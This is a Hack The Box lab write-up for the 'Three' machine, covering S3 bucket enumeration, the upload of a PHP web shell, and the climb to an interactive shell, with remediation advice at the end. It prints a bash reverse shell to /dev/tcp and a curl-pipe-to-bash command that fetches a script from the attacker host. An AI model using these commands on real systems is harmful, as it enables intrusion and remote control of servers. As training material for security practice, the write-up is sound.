-------------------------
Prerequisites & Lab Setup
-------------------------

**Attacker OS:** Kali Linux\
**Target Machine:** Hack The Box - Three\
**Target IP Address:** `10.129.48.73`  
**Connection Profile:** OpenVPN (`tun0`)

-------------------------
Executive Summary
-------------------------

Three is an entry-level Linux machine designed to demonstrate the severe operational security risks associated with misconfigured cloud storage solutions. The target environment hosts a public-facing web application that depends on an Amazon Simple Storage Service (*S3*) bucket backend for static object storage. By conducting subdomain enumeration and virtual host fuzzing, an external attacker can discover the specific cloud infrastructure routing endpoint.

Due to a failure to implement proper access control lists (*ACLs*) on the S3 bucket, the storage infrastructure allows unauthenticated read and write permissions globally. Leveraging the AWS Command Line Interface (*CLI*), an attacker can interact natively with the exposed backend bucket, upload an arbitrary backend web script, and subsequently execute commands remotely on the host server to claim full compromise.

-----------------------------
1\. Enumeration & Footprinting
-----------------------------

### Task 1: Initial Network Infrastructure Assessment

To establish an operational map of the target environment and detect active listening network services, an aggressive **Nmap** scan was initiated using the default safe scripts (`-sC`) and service version inspection (`-sV`) switches across all open TCP ports (`-p-, --open`).
````
nmap -sC -sV -p- --open 10.129.48.73
````

The network scan returned the following two open TCP ports, mapping out the available attack surface:
- **Port 22/tcp (*SSH*): Running OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (*Ubuntu Linux; protocol 2.0*).**
- **Port 80/tcp (*HTTP*): Serving an Apache httpd 2.4.29 web server instance with the site title "**The Toppers**".**

-----------------------------
2\. Web Application & Domain Analysis
-----------------------------

### Task 2 - 3: Virtual Host Verification & Resolution

Navigating directly to the web service via the target IP address (`http://10.129.48.73`) routes the browser to a public-facing portfolio page for a band named "**The Toppers**". Crucially, inspecting the "**Contact**" section of the page reveals an organisational email domain used by the entity:

- **Identified Domain:** `thetoppers.htb`

Because the infrastructure relies on an isolated lab environment lacking internal public DNS propagation, attempting to resolve this host address via standard nameservers causes connection failures in tools and browsers. To fix this, local hostname resolution mapping must be established manually. By appending the target IP address and domain pair to the `/etc/hosts` file on the attacker OS, network utilities can translate the domain correctly.

----------------------------------------
3\. Cloud Infrastructure Fuzzing
----------------------------------------

### Task 4 - 5: Subdomain Discovery & Cloud Service Identification

With the base apex domain mapping successfully to the target host, automated virtual host fuzzing was conducted to uncover non-public routing endpoints or development subdomains. `Gobuster` was executed in `vhost` enumeration mode, using a standard wordlist from the `SecLists` repository to append common prefixes onto `thetoppers.htb`.

The automated discovery process successfully exposed an explicitly routed cloud asset endpoint:
````
gobuster vhost -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://thetoppers.htb/ --append-domain
````

- **Discovered Subdomain:** `s3.thetoppers.htb (HTTP Status: 404, Size: 21)`

To confirm the architecture powering this endpoint, the `/etc/hosts` configuration was updated to map `s3.thetoppers.htb`  to `10.129.48.73`. Direct browser inspection or programmatic verification of `http://s3.thetoppers.htb`  responds with a distinct JSON structural output: `{"status": "running"}`. This signature strongly points to an active `Amazon S3 (Simple Storage Service)` cloud engine instance running locally within a containerised mock platform or standalone implementation.

--------------------------------------
4\. Cloud Asset Interrogation
--------------------------------------

### Task 6 - 8: Unauthenticated AWS Bucket Enumeration

To query, inspect, and map the configuration parameters of the discovered cloud bucket storage layer, the native `awscli` suite was used. Prior to executing API storage calls, the utility is provisioned with arbitrary authentication stubs via the configuration utility to bypass local CLI runtime errors.

````
aws configure  
AWS Access Key ID [None]: temp  
AWS Secret Access Key [None]: temp  
Default region name [None]: temp  
Default output format [None]: temp  
````

With the stub profile initialised, a bucket listing call was directed at the target's explicit custom web routing endpoint via the `--endpoint-url` attribute.
````
aws --endpoint=http://s3.thetoppers.htb s3 ls
````

The API response validates the existence of a storage volume named `thetoppers.htb`. Secondary enumeration calls were executed to recursively list the deeper filesystem structures of this container block.
````
aws --endpoint=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
````

The structure matches the explicit document root (`/var/www/html`) of a standard Apache deployment. Key signs include the configuration `.htaccess` file and the root application landing page `index.php`. This confirms that the server engine reads contents out of this bucket dynamically to serve web traffic. This indicates that the host environment is running `PHP` as its backend server-side scripting language.

-------------------------------------------
5\. Exploitation & Remote Code Execution
-------------------------------------------

### Task 9: Arbitrary Storage Weaponisation

The presence of unauthenticated global write capabilities across the live document root allows a direct avenue for application code injection. An attacker can write an interactive single-line PHP web shell (`shell.php`) locally to leverage the backend system execution function.

Using the AWS CLI utility, the arbitrary shell payload was successfully uploaded directly into the public cloud storage folder root.
````
aws --endpoint=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb/shell.php
````

To verify code processing and achieve initial entry-level remote access, a standard HTTP GET parameter check was executed by passing system verification directives (`id`) to the newly accessible script.  
- **Target URL:** `http://thetoppers.htb/shell.php?cmd=id`
- **Response Output:** `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

The response verifies successful Remote Code Execution under the privilege envelope of the low-privileged `www-data` service worker account.

### A\. Operational Shell Upgrade

To pivot from limited web shell execution to an interactive operational terminal, an automated Bash reverse shell command string (*visit [revshell](https://www.revshells.com/)* ) was configured to feed back to an active listening terminal on the attacker instance.
````
#!/bin/bash  
bash -i >& /dev/tcp/Attacker IP Address/4545 0>&1
````

A local staging port handler is created via Python (`python3 -m http.server 8050`) to host the operational utility script, alongside a `netcat` instance listening on port 4545. By triggering the remote web shell execution engine to download and pipe the script directly into bash (`curl http://<Attacker IP Address>/shell.sh | bash`), an interactive, stateful terminal connection is caught.

- **Target URL:** `http://thetoppers.htb/shell.php?cmd=curl http://<Attacker IP Address>/shell.sh | bash`
- **Response Output:** ***Interactive Shell***

### B\. Flag

Target data capture from host folder path.
````
cd /var/www
ls -la
cat flag.txt
````

------------
Tools Used
------------

|**Tool**| **Purpose** |
| --- | --- |
|**Nmap**|Network mapping engine used for target service detection and validation of open TCP listening ports.|
|**Gobuster**|Virtual host and subdomain directory fuzzing tool used to discover custom infrastructure endpoints.|
|**AWS CLI**|Native cloud interface management command-line utility used to query, list, and write objects to remote S3 targets.|
|**Netcat**|Core network piping utility configured as an active socket handler to capture inbound reverse connection access shells.|

----------------------------
Remediation Recommendations
----------------------------

1. **Enforce Rigid Object Storage Access Control Lists (*ACLs*):** Restrict public anonymous read/write visibility definitions across the S3 storage architecture. Enforce strict Identity and Access Management (*IAM*) privilege boundaries so that only authenticated backend application server accounts can make configuration changes or upload content.

2. **Decouple the Web Application Root from Upload Paths:** Never host web application script executions (`.php`) inside directories mapped directly to dynamic cloud upload folders. Static content file paths must be handled safely, or user file executions must be entirely restricted at the server configurations block level.

3. **Restrict Outbound Networking Capabilities:** Implement egress firewall monitoring rules on web execution servers to block non-essential outbound connections. Breaking arbitrary external TCP calls limits an attacker's ability to pull operational reverse shells back out of the perimeter.

---

> ← [Back to Home](Home) | [Next → HackTheBox Labs: Vaccine](Vaccine)
